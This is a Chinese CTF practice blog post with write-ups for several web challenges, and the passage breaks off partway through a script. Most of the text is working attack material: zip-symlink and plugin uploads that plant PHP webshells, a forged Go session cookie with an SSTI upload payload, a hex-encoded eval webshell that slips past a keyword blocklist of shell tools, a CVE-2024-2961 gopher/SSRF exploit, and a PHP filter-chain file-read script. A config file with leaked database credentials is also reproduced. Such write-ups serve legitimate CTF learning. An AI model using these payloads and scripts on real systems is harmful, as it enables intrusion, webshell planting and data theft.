---
title: 每日一题
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98
published_at: '2026-04-01'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- -web -misc
summary: 2026.4.1 2023ciscn unzip点开发现有文件上传，随便上传一点发现跳转到了源码界面。 12345678910<?phperror_reporting(0);highlight_file(__FILE__);$finfo
  = finfo_open(FILEINFO_MIME_TYPE);if (finf...
license: 版权归原作者所有
content_hash: sha256:9bc466be3c4f239471c89e6be4474f3cf46a741042c15bd8226dc35221561900
---

> **原文标题**：每日一题
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98>
> **发布日期**：2026-04-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2026.4.1 2023ciscn unzip

点开发现有文件上传，随便上传一点发现跳转到了源码界面。

```php
<?php
error_reporting(0);
highlight_file(__FILE__);

$finfo = finfo_open(FILEINFO_MIME_TYPE);
if (finfo_file($finfo, $_FILES["file"]["tmp_name"]) === 'application/zip'){
    exec('cd /tmp && unzip -o ' . $_FILES["file"]["tmp_name"]);
};

//only this!
```

可以发现就是很简单的一个操作，检查文件是否为zip然后解压到/tmp目录。没有任何过滤，可以轻松上传木马，但是问题在于我们访问不了/tmp目录，没法接触到木马文件。

这里主要考察的知识点是软连接

软连接是linux中一个常用命令， 它的功能是为某一个文件在另外一个位置建立一个同步的链接。软连接类似与c语言中的指针，传递的是文件的地址； 更形象一些，软连接类似于WINDOWS系统中的快捷方式。 例如，在a文件夹下存在一个文件hello，如果在b文件夹下也需要访问hello文件，那么一个做法就是把hello复制到b文件夹下，另一个做法就是在b文件夹下建立hello的软连接。通过软连接，就不需要复制文件了，相当于文件只有一份，但在两个文件夹下都可以访问。

所以思路大致就是先上传一个link建立软链接，然后再上传shell。

```bash
ln -s /var/www/html test //创建软连接
 zip -ymlinks 1.zip test //压缩获得1.zip
 rm test //删除，不然创建不了目录
 mkdir test
 cd test
 echo '<?=system($_POST[1])?>' >> shell.php
 cd ../
 zip -r test.zip ./  //创建木马压缩包
```

然后上传1.zip和test.zip

访问shell.php，成功rce

cat /flag即可

# 2026.4.2 2023ciscn go_session

有附件，是白盒。

main.go

```go
package main

import (
	"github.com/gin-gonic/gin"
	"main/route"
)

func main() {
	// 初始化 Gin 默认引擎（包含日志与恢复中间件）
	r := gin.Default()
	// 首页路由：初始化访客会话
	r.GET("/", route.Index)
	// 管理路由：仅允许 session 中 name=admin 访问
	r.GET("/admin", route.Admin)
	// 内部转发路由：访问本地 Flask 服务
	r.GET("/flask", route.Flask)
	// 监听 80 端口，对所有网卡开放
	r.Run("0.0.0.0:80")
}
```

route.go

```go
package route

import (
	"github.com/flosch/pongo2/v6"
	"github.com/gin-gonic/gin"
	"github.com/gorilla/sessions"
	"html"
	"io"
	"net/http"
	"os"
)

var store = sessions.NewCookieStore([]byte(os.Getenv("SESSION_KEY")))

// Index 初始化会话，并为首次访问者设置默认身份 guest。
func Index(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == nil {
		session.Values["name"] = "guest"
		err = session.Save(c.Request, c.Writer)
		if err != nil {
			http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
			return
		}
	}

	c.String(200, "Hello, guest")
}

// Admin 仅允许 session 中 name=admin 的用户访问。
// 该处理器仍然把用户输入动态拼接到模板字符串中。
func Admin(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] != "admin" {
		http.Error(c.Writer, "N0", http.StatusInternalServerError)
		return
	}
	name := c.DefaultQuery("name", "ssti")
	xssWaf := html.EscapeString(name)
	tpl, err := pongo2.FromString("Hello " + xssWaf + "!")
	if err != nil {
		// 请求路径中直接 panic 可能造成不必要的服务中断。
		panic(err)
	}
	out, err := tpl.Execute(pongo2.Context{"c": c})
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	c.String(200, out)
}

// Flask 将用户可控的路径片段转发到本地 Flask 服务。
func Flask(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == nil {
		if err != nil {
			http.Error(c.Writer, "N0", http.StatusInternalServerError)
			return
		}
	}
	// name 未做白名单限制，可能被用于探测 127.0.0.1:5000 的内部路径。
	resp, err := http.Get("http://127.0.0.1:5000/" + c.DefaultQuery("name", "guest"))
	if err != nil {
		// 错误被直接吞掉，调用方拿不到明确失败信息。
		return
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	c.String(200, string(body))
}
```

结合题目名字，猜测session_sey为空字符，伪造admin session，脚本如下：

```go
package main

import (
	"fmt"
	"github.com/gorilla/securecookie"
)

func main() {
	sc := securecookie.New([]byte(""), nil)
	v := map[interface{}]interface{}{"name": "admin"}
	s, err := sc.Encode("session-name", v)
	if err != nil {
		panic(err)
	}
	fmt.Println(s)
}
```

得到session`**session-name**=**MTc3NTE5ODYzN3xEWDhFQVFMX2dBQUJFQUVRQUFBal80QUFBUVp6ZEhKcGJtY01CZ0FFYm1GdFpRWnpkSEpwYm1jTUJ3QUZZV1J0YVc0PXw0U7MhQ-CA1QNWSUq8iW5B6_XvqdsNNXtW926qyh6osA**==`

然后访问/admin，提示ssti。

访问/flask?name，得到

```html
<!doctype html>
<html lang=en>
  <head>
    <title>werkzeug.exceptions.BadRequestKeyError: 400 Bad Request: The browser (or proxy) sent a request that this server could not understand.
KeyError: 'name'
 // Werkzeug Debugger</title>
    <link rel="stylesheet" href="?__debugger__=yes&amp;cmd=resource&amp;f=style.css">
    <link rel="shortcut icon"
        href="?__debugger__=yes&amp;cmd=resource&amp;f=console.png">
    <script src="?__debugger__=yes&amp;cmd=resource&amp;f=debugger.js"></script>
    <script>
      var CONSOLE_MODE = false,
          EVALEX = true,
          EVALEX_TRUSTED = false,
          SECRET = "3IRC8NQNfmRRIwy4qHJg";
    </script>
  </head>
  <body style="background-color: #fff">
    <div class="debugger">
<h1>BadRequestKeyError</h1>
<div class="detail">
  <p class="errormsg">werkzeug.exceptions.BadRequestKeyError: 400 Bad Request: The browser (or proxy) sent a request that this server could not understand.
KeyError: &#39;name&#39;
</p>
</div>
<h2 class="traceback">Traceback <em>(most recent call last)</em></h2>
<div class="traceback">
  <h3></h3>
  <ul><li><div class="frame" id="frame-140141112539728">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">2213</em>,
      in <code class="function">__call__</code></h4>
  <div class="source library"><pre class="line before"><span class="ws">    </span>def __call__(self, environ: dict, start_response: t.Callable) -&gt; t.Any:</pre>
<pre class="line before"><span class="ws">        </span>&#34;&#34;&#34;The WSGI server calls the Flask application object as the</pre>
<pre class="line before"><span class="ws">        </span>WSGI application. This calls :meth:`wsgi_app`, which can be</pre>
<pre class="line before"><span class="ws">        </span>wrapped to apply middleware.</pre>
<pre class="line before"><span class="ws">        </span>&#34;&#34;&#34;</pre>
<pre class="line current"><span class="ws">        </span>return self.wsgi_app(environ, start_response)</pre></div>
</div>

<li><div class="frame" id="frame-140141112540064">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">2193</em>,
      in <code class="function">wsgi_app</code></h4>
  <div class="source library"><pre class="line before"><span class="ws">            </span>try:</pre>
<pre class="line before"><span class="ws">                </span>ctx.push()</pre>
<pre class="line before"><span class="ws">                </span>response = self.full_dispatch_request()</pre>
<pre class="line before"><span class="ws">            </span>except Exception as e:</pre>
<pre class="line before"><span class="ws">                </span>error = e</pre>
<pre class="line current"><span class="ws">                </span>response = self.handle_exception(e)</pre>
<pre class="line after"><span class="ws">            </span>except:  # noqa: B001</pre>
<pre class="line after"><span class="ws">                </span>error = sys.exc_info()[1]</pre>
<pre class="line after"><span class="ws">                </span>raise</pre>
<pre class="line after"><span class="ws">            </span>return response(environ, start_response)</pre>
<pre class="line after"><span class="ws">        </span>finally:</pre></div>
</div>

<li><div class="frame" id="frame-140141112539952">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">2190</em>,
      in <code class="function">wsgi_app</code></h4>
  <div class="source library"><pre class="line before"><span class="ws">        </span>ctx = self.request_context(environ)</pre>
<pre class="line before"><span class="ws">        </span>error: BaseException | None = None</pre>
<pre class="line before"><span class="ws">        </span>try:</pre>
<pre class="line before"><span class="ws">            </span>try:</pre>
<pre class="line before"><span class="ws">                </span>ctx.push()</pre>
<pre class="line current"><span class="ws">                </span>response = self.full_dispatch_request()</pre>
<pre class="line after"><span class="ws">            </span>except Exception as e:</pre>
<pre class="line after"><span class="ws">                </span>error = e</pre>
<pre class="line after"><span class="ws">                </span>response = self.handle_exception(e)</pre>
<pre class="line after"><span class="ws">            </span>except:  # noqa: B001</pre>
<pre class="line after"><span class="ws">                </span>error = sys.exc_info()[1]</pre></div>
</div>

<li><div class="frame" id="frame-140141112539616">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">1486</em>,
      in <code class="function">full_dispatch_request</code></h4>
  <div class="source library"><pre class="line before"><span class="ws">            </span>request_started.send(self, _async_wrapper=self.ensure_sync)</pre>
<pre class="line before"><span class="ws">            </span>rv = self.preprocess_request()</pre>
<pre class="line before"><span class="ws">            </span>if rv is None:</pre>
<pre class="line before"><span class="ws">                </span>rv = self.dispatch_request()</pre>
<pre class="line before"><span class="ws">        </span>except Exception as e:</pre>
<pre class="line current"><span class="ws">            </span>rv = self.handle_user_exception(e)</pre>
<pre class="line after"><span class="ws">        </span>return self.finalize_request(rv)</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws">    </span>def finalize_request(</pre>
<pre class="line after"><span class="ws">        </span>self,</pre>
<pre class="line after"><span class="ws">        </span>rv: ft.ResponseReturnValue | HTTPException,</pre></div>
</div>

<li><div class="frame" id="frame-140141112539504">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">1484</em>,
      in <code class="function">full_dispatch_request</code></h4>
  <div class="source library"><pre class="line before"><span class="ws"></span> </pre>
<pre class="line before"><span class="ws">        </span>try:</pre>
<pre class="line before"><span class="ws">            </span>request_started.send(self, _async_wrapper=self.ensure_sync)</pre>
<pre class="line before"><span class="ws">            </span>rv = self.preprocess_request()</pre>
<pre class="line before"><span class="ws">            </span>if rv is None:</pre>
<pre class="line current"><span class="ws">                </span>rv = self.dispatch_request()</pre>
<pre class="line after"><span class="ws">        </span>except Exception as e:</pre>
<pre class="line after"><span class="ws">            </span>rv = self.handle_user_exception(e)</pre>
<pre class="line after"><span class="ws">        </span>return self.finalize_request(rv)</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws">    </span>def finalize_request(</pre></div>
</div>

<li><div class="frame" id="frame-140141112540176">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/flask/app.py"</cite>,
      line <em class="line">1469</em>,
      in <code class="function">dispatch_request</code></h4>
  <div class="source library"><pre class="line before"><span class="ws">            </span>and req.method == &#34;OPTIONS&#34;</pre>
<pre class="line before"><span class="ws">        </span>):</pre>
<pre class="line before"><span class="ws">            </span>return self.make_default_options_response()</pre>
<pre class="line before"><span class="ws">        </span># otherwise dispatch to the handler for that endpoint</pre>
<pre class="line before"><span class="ws">        </span>view_args: dict[str, t.Any] = req.view_args  # type: ignore[assignment]</pre>
<pre class="line current"><span class="ws">        </span>return self.ensure_sync(self.view_functions[rule.endpoint])(**view_args)</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws">    </span>def full_dispatch_request(self) -&gt; Response:</pre>
<pre class="line after"><span class="ws">        </span>&#34;&#34;&#34;Dispatches the request and on top of that performs request</pre>
<pre class="line after"><span class="ws">        </span>pre and postprocessing as well as HTTP exception catching and</pre>
<pre class="line after"><span class="ws">        </span>error handling.</pre></div>
</div>

<li><div class="frame" id="frame-140141112540288">
  <h4>File <cite class="filename">"/app/server.py"</cite>,
      line <em class="line">7</em>,
      in <code class="function">index</code></h4>
  <div class="source "><pre class="line before"><span class="ws"></span> </pre>
<pre class="line before"><span class="ws"></span>app = Flask(__name__)</pre>
<pre class="line before"><span class="ws"></span> </pre>
<pre class="line before"><span class="ws"></span>@app.route(&#39;/&#39;)</pre>
<pre class="line before"><span class="ws"></span>def index():</pre>
<pre class="line current"><span class="ws">    </span>name = request.args[&#39;name&#39;]</pre>
<pre class="line after"><span class="ws">    </span>return name + &#34; no ssti&#34;</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws"></span>if __name__ == &#34;__main__&#34;:</pre>
<pre class="line after"><span class="ws">    </span>app.run(host=&#34;127.0.0.1&#34;, port=5000, debug=True)</pre></div>
</div>

<li><div class="frame" id="frame-140141112540400">
  <h4>File <cite class="filename">"/usr/local/lib/python3.9/dist-packages/werkzeug/datastructures/structures.py"</cite>,
      line <em class="line">192</em>,
      in <code class="function">__getitem__</code></h4>
  <div class="source library"><pre class="line before"><span class="ws"></span> </pre>
<pre class="line before"><span class="ws">        </span>if key in self:</pre>
<pre class="line before"><span class="ws">            </span>lst = dict.__getitem__(self, key)</pre>
<pre class="line before"><span class="ws">            </span>if len(lst) &gt; 0:</pre>
<pre class="line before"><span class="ws">                </span>return lst[0]</pre>
<pre class="line current"><span class="ws">        </span>raise exceptions.BadRequestKeyError(key)</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws">    </span>def __setitem__(self, key, value):</pre>
<pre class="line after"><span class="ws">        </span>&#34;&#34;&#34;Like :meth:`add` but removes an existing key first.</pre>
<pre class="line after"><span class="ws"></span> </pre>
<pre class="line after"><span class="ws">        </span>:param key: the key for the value.</pre></div>
</div>
</ul>
  <blockquote>werkzeug.exceptions.BadRequestKeyError: 400 Bad Request: The browser (or proxy) sent a request that this server could not understand.
KeyError: &#39;name&#39;
</blockquote>
</div>

<div class="plain">
    <p>
      This is the Copy/Paste friendly version of the traceback.
    </p>
    <textarea cols="50" rows="10" name="code" readonly>Traceback (most recent call last):
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 2213, in __call__
    return self.wsgi_app(environ, start_response)
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 2193, in wsgi_app
    response = self.handle_exception(e)
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 2190, in wsgi_app
    response = self.full_dispatch_request()
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 1486, in full_dispatch_request
    rv = self.handle_user_exception(e)
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 1484, in full_dispatch_request
    rv = self.dispatch_request()
  File &#34;/usr/local/lib/python3.9/dist-packages/flask/app.py&#34;, line 1469, in dispatch_request
    return self.ensure_sync(self.view_functions[rule.endpoint])(**view_args)
  File &#34;/app/server.py&#34;, line 7, in index
    name = request.args[&#39;name&#39;]
  File &#34;/usr/local/lib/python3.9/dist-packages/werkzeug/datastructures/structures.py&#34;, line 192, in __getitem__
    raise exceptions.BadRequestKeyError(key)
werkzeug.exceptions.BadRequestKeyError: 400 Bad Request: The browser (or proxy) sent a request that this server could not understand.
KeyError: &#39;name&#39;
</textarea>
</div>
<div class="explanation">
  The debugger caught an exception in your WSGI application.  You can now
  look at the traceback which led to the error.  <span class="nojavascript">
  If you enable JavaScript you can also use additional features such as code
  execution (if the evalex feature is enabled), automatic pasting of the
  exceptions and much more.</span>
</div>
      <div class="footer">
        Brought to you by <strong class="arthur">DON'T PANIC</strong>, your
        friendly Werkzeug powered traceback interpreter.
      </div>
    </div>

    <div class="pin-prompt">
      <div class="inner">
        <h3>Console Locked</h3>
        <p>
          The console is locked and needs to be unlocked by entering the PIN.
          You can find the PIN printed out on the standard output of your
          shell that runs the server.
        <form>
          <p>PIN:
            <input type=text name=pin size=14>
            <input type=submit name=btn value="Confirm Pin">
        </form>
      </div>
    </div>
  </body>
</html>

<!--

Traceback (most recent call last):
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 2213, in __call__
    return self.wsgi_app(environ, start_response)
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 2193, in wsgi_app
    response = self.handle_exception(e)
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 2190, in wsgi_app
    response = self.full_dispatch_request()
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 1486, in full_dispatch_request
    rv = self.handle_user_exception(e)
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 1484, in full_dispatch_request
    rv = self.dispatch_request()
  File "/usr/local/lib/python3.9/dist-packages/flask/app.py", line 1469, in dispatch_request
    return self.ensure_sync(self.view_functions[rule.endpoint])(**view_args)
  File "/app/server.py", line 7, in index
    name = request.args['name']
  File "/usr/local/lib/python3.9/dist-packages/werkzeug/datastructures/structures.py", line 192, in __getitem__
    raise exceptions.BadRequestKeyError(key)
werkzeug.exceptions.BadRequestKeyError: 400 Bad Request: The browser (or proxy) sent a request that this server could not understand.
KeyError: 'name'

-->
Yak
```

重点看

```python
app = Flask(__name__)

@app.route('/')
def index():
    name = request.args['name']
    return name + " no ssti"

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000, debug=True)
```

发现开启了debug，也就是说允许热加载。ssti，payload如下：

```http
GET /admin?name={{c.SaveUploadedFile(c.FormFile(c.HandlerName()|last),c.Request.Referer())}} HTTP/1.1
Host: 8ceb6398-8070-421c-98cb-4b62ee031fb7.challenge.ctf.show
Referer: /app/server.py
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary8ALIn5Z2C3VlBqND
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Cookie: session-name=MTc3NTE5ODYzN3xEWDhFQVFMX2dBQUJFQUVRQUFBal80QUFBUVp6ZEhKcGJtY01CZ0FFYm1GdFpRWnpkSEpwYm1jTUJ3QUZZV1J0YVc0PXw0U7MhQ-CA1QNWSUq8iW5B6_XvqdsNNXtW926qyh6osA==
Upgrade-Insecure-Requests: 1
Content-Length: 423

------WebKitFormBoundary8ALIn5Z2C3VlBqND
Content-Disposition: form-data; name="n"; filename="1.py"
Content-Type: text/plain

from flask import *
import os
app = Flask(__name__)

@app.route('/')
def index():
    name = request.args['name']
    file=os.popen(name).read()
    return file

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
------WebKitFormBoundary8ALIn5Z2C3VlBqND--
```

然后访问/flask?name=?name=env即可获得flag

# 2026.4.3 2024ciscn simple_php

访问，直接得到了源码

```php
<?php
ini_set('open_basedir', '/var/www/html/');
error_reporting(0);

if(isset($_POST['cmd'])){
    $cmd = escapeshellcmd($_POST['cmd']);
     if (!preg_match('/ls|dir|nl|nc|cat|tail|more|flag|sh|cut|awk|strings|od|curl|ping|\*|sort|ch|zip|mod|sl|find|sed|cp|mv|ty|grep|fd|df|sudo|more|cc|tac|less|head|\.|{|}|tar|zip|gcc|uniq|vi|vim|file|xxd|base64|date|bash|env|\?|wget|\'|\"|id|whoami/i', $cmd)) {
         system($cmd);
}
}

show_source(__FILE__);
?>
```

于是可以使用 `php -r phpinfo();` 函数来查看 PHP 的配置

可以用php -r来写入恶意代码

```php
cmd=php -r system(hex2bin(substr(a6563686f20223c3f70687020406576616c285c245f504f53545b277368656c6c275d293b3f3e22203e206368696e6f2e706870,1)));
```

其中`6563686f20223c3f70687020406576616c285c245f504f53545b277368656c6c275d293b3f3e22203e206368696e6f2e706870`

为`echo "<?php @eval(\$_POST['shell']);?>" > chino.php`的16进制。

然后shell=system(‘mysqldump -uroot -proot –all-databases’);

然后查找flag即可。

# 2026.4.4 WHUCTF2025 迷雾森林

首先扫描目录，发现存在git泄露

查看config.php:

```
<?php
//MySQL database host
const DB_HOST = 'localhost';
//Database username
const DB_USER = 'gokuku';
//Database user password
const DB_PASSWD = 'tghs7^4He8&lA#3C';
//Database name
const DB_NAME = 'emlog';
//Database Table Prefix
const DB_PREFIX = 'emlog_';
//Auth key
const AUTH_KEY = 'pL7fDdNIuK*XSWu60Ia8dhL06ZY1qBk)3fa31b52dd6ebc517e5492d43d77e61c';
//Cookie name
const AUTH_COOKIE_NAME = 'EM_AUTHCOOKIE_6CMoTczRXUT1SxhDnJxRZNwd1ubO4rXm';
```

发现数据库的用户名和password，猜测密码复用，登陆成功。

这里也可以使用Auth_key来构造永真式来进行绕过，参考：[VNCTF2025-WEB - EddieMurphy’s blog](https://eddiemurphy89.github.io/2025/02/09/VNCTF2025-WEB/#ez-emlog)

网络查询发现emlog存在文件上传漏洞，参考：[emlog文件上传漏洞分析（CNVD-2025-04611）-先知社区](https://xz.aliyun.com/news/17803)

创建一个shell文件夹，里面写一个shell.php内容如下：

```
<?=eval($_POST[1])?>
```

然后压缩，上传。

接着访问/content/plugins/shell/shell.php即可rce。

POST传参1=system(‘cat /flag’);即可获得flag

现在想想这一题也不算难，因为好心的goku直接把用户名和密码给我们了。但是当时没有做出来（

反思下，当时对cms,框架之类的了解的不多，自己在那边读php代码也不知道在干什么（

# 2026.4.5 WHUCTF2025 冰封峡谷

签到题，依据题目发包即可。

官方exp如下：

```python
import socket

host = "125.220.147.47"
port = 49221
path = b"/flag.txt\xa0"

# 创建 TCP 连接
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((host, port))

request = b"GET " + path + b" HTTP/1.1\r\nHost: " + host.encode() + b"\r\nConnection: close\r\n\r\n"
s.sendall(request)

# 读取响应
response = b""
while True:
    data = s.recv(1024)
    if not data:
        break
    response += data

s.close()

# 打印完整响应
print(response.decode(errors="ignore"))
```

# 2026.4.6 WHUCTF2025 熔烬裂谷-revenge

dawn.php源码：

```php
<?php
$file = $_POST['url_image'];
?>
<?php
//reousrce code is in ./picture/dawn.txt
if (!isset($_POST['url_image'])) {
    // 获取图片内容
    $imageUrl = 'http://i.postimg.cc/CL9rHhBL/60933562efee5a81ddce9b14f055c8b7.jpg';
    $imageData = file_get_contents($imageUrl);

    if ($imageData === false) {
        die('无法加载图片，请检查 URL 是否正确。');
    }
    // 将图片内容转换为 base64 编码
    $base64Image = base64_encode($imageData);
    //存入图库
    file_put_contents('./picture/image.jpg', $imageData);
?>

<?php
} else if (isset($_POST['url_image'])) {
    $imageData = file_get_contents($file);

    // 将图片内容转换为 base64 编码
    $base64Image = base64_encode($imageData);
    //存入图库
    file_put_contents('./picture/image.jpg', $imageData);
}
```

重点为 $imageData = file_get_contents($imageUrl);

存在CVE-2024-2961，详情参考[CVE-2024-2961 漏洞分析 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/403508.html)

可以将读取文件变成rce

题目预期链基本已经明确：

1. 利用内部 Go 服务的 `/query` 发起 SSRF。
2. 因为允许 `gopher://`，所以可以伪造原始 HTTP 请求打内网 Apache。
3. 通过 `gopher://127.0.0.1:80` 发送 `POST /dawn.php`。
4. 在 `url_image` 中传入 `php://filter/...`，获得稳定的任意文件读。
5. 继续利用 `cnext`（glibc `iconv` 相关链）实现 PHP 进程内 RCE。
6. RCE 后直接执行 `/readflag` 读取真实 flag。

官方exp如下：

```python
import requests
import urllib
import base64
from cnext.cnext import Exploit
from dataclasses import dataclass

class ExpRemote():
    def __init__(self, url: str) -> None:
        self.url = url

    def send(self, path):
        path = urllib.parse.quote(path)
        form = \
"""POST /dawn.php HTTP/1.1
Host: 127.0.0.1:80
Content-Type: application/x-www-form-urlencoded
Content-Length: {}

url_image={}
""".format(len(path) + 10, path)
        # print(form)
        form = urllib.parse.quote(form)
        form = form.replace('%0A','%0D%0A')

        payload = """gopher://127.0.0.1:80/_{}""".format(form)
        return requests.get(url=self.url+'/query',params={"url": payload})

    def download(self, path: str) -> bytes:
        path = f"php://filter/convert.base64-encode/resource={path}"
        res = self.send(path)
        data = requests.get(url=self.url+'/query', params={"url": 'http://127.0.0.1/picture/image.jpg'})
        res = data.json()['result']
        if len(res) % 4 != 0:
           res +=  (4 - (len(res) % 4)) * '='
        return base64.b64decode(res.encode())

@dataclass
class CnextExploit(Exploit):
    def __post_init__(self):
        super().__post_init__()
        self.remote = ExpRemote(self.url)

CnextExploit(url="http://125.220.147.47:49509", command="touch /tmp/pwn").run()
```

# 2025.4.7 WHUCTF2025 龙之试炼

点进去，发现存在源码：

```php
<?php
highlight_file(__FILE__);
$file = "web-dog.png"; // 图片路径
//dawn.php
if (!isset($_POST['f'])) {
    $info = getimagesize($file);
    echo "宽度: " . $info[0] . " 像素<br>";
    echo "高度: " . $info[1] . " 像素<br>";
    echo "MIME 类型: " . $info['mime'] . "<br>";
} else {
    $info = getimagesize($_POST['f']);
}
?>
<html>
    <img src="web-dog.png" alt="示例图片">
</html>
宽度: 1297
```

查看注释dawn.php，访问后显示see me?

要想办法拿到dawn.php源码.

侧信道攻击，参考链接：

[PHP Filter链——基于oracle的文件读取攻击 - “我不是二次元!”](<https://m1racle-7.github.io/2024/10/07/PHP> Filter链——基于oracle的文件读取攻击/)

[(*´∇｀*) 欢迎回来！](https://www.cnblogs.com/EddieMurphy-blogs/p/18066696)

通用脚本如下：

```python
import requests
import sys
from base64 import b64decode

"""
核心思路：
把 PHP 的内存限制当成一个报错预言机。重复应用 `convert.iconv.L1.UCS-4LE`
会让字符串长度每次膨胀为原来的 4 倍，因此只要输入非空，很快就会触发 500 错误。
于是我们就得到了一个“字符串是否为空”的判定器。

核心思路 2：
`dechunk` 过滤器很关键。
https://github.com/php/php-src/blob/01b3fc03c30c6cb85038250bb5640be3a09c6a32/ext/standard/filters.c#L1724
它原本看起来像是为 HTTP 相关场景实现的，但这里更重要的行为是：
如果字符串中没有换行，那么当且仅当字符串以 `A-Fa-f0-9` 开头时，
它会把整个字符串清空；否则保持原样。
这和上面的报错预言机可以完美配合。比如已知 flag 以 `D` 开头时，下面这条过滤链：

dechunk|convert.iconv.L1.UCS-4LE|convert.iconv.L1.UCS-4LE|[...]|convert.iconv.L1.UCS-4LE

就不会触发 500 错误。

剩余任务：
现在我们已经能判断首字符是否属于 `A-Fa-f0-9`。
接下来真正困难的部分是：
- 想办法把不是首位的字符“搬运”到前面
- 更精确地判断当前首位到底是哪一个字符
"""

def join(*x):
    return '|'.join(x)

def err(s):
    print(s)
    raise ValueError

# 唯一修改点
def req(s):
    data = {
        '0': f'php://filter/{s}/resource=/flag'
    }
    #return requests.post('http://localhost:5000/index.php', data=data).status_code == 500

    url='http://127.0.0.1:8099/?my[secret.flag=C:8:"Saferman":0:{}&secret='+f'php://filter/{s}/resource=/flag'
    return requests.get(url=url).status_code == 500

"""
步骤 1：
后面的利用只在两个条件同时满足时才能正常工作：
- 字符串只能包含 `a-zA-Z0-9`
- 字符串末尾必须是两个等号 `==`

对 flag 文件做两次 base64 编码可以满足第一个条件。

但我们并不知道 flag 文件的长度，因此不能保证结果一定以 `==` 结尾。

如果 base64 结果末尾存在等号，重复应用 `convert.quoted-printable-encode`
才会持续额外消耗内存，所以这里也可以把它当成一个预言机。
如果双重 base64 后末尾不是两个等号，就继续用 `convert.iconv..CSISO2022KR`
在开头补垃圾数据，直到满足条件为止。
"""

blow_up_enc = join(*['convert.quoted-printable-encode']*1000)
blow_up_utf32 = 'convert.iconv.L1.UCS-4LE'
blow_up_inf = join(*[blow_up_utf32]*50)

header = 'convert.base64-encode|convert.base64-encode'

# 先测出触发内存爆炸所需的基准次数
print('Calculating blowup')
baseline_blowup = 0
for n in range(100):
    payload = join(*[blow_up_utf32]*n)
    if req(f'{header}|{payload}'):
        baseline_blowup = n
        break
else:
    err('something wrong')

print(f'baseline blowup is {baseline_blowup}')

trailer = join(*[blow_up_utf32]*(baseline_blowup-1))

assert req(f'{header}|{trailer}') == False

print('detecting equals')
j = [
    req(f'convert.base64-encode|convert.base64-encode|{blow_up_enc}|{trailer}'),
    req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode{blow_up_enc}|{trailer}'),
    req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KR|convert.base64-encode|{blow_up_enc}|{trailer}')
]
print(j)
if sum(j) != 2:
    err('something wrong')
if j[0] == False:
    header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode'
elif j[1] == False:
    header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KRconvert.base64-encode'
elif j[2] == False:
    header = f'convert.base64-encode|convert.base64-encode'
else:
    err('something wrong')
print(f'j: {j}')
print(f'header: {header}')

"""
步骤 2：
此时我们已经把目标变成了如下形式：
[若干个 a-zA-Z0-9 字符]==

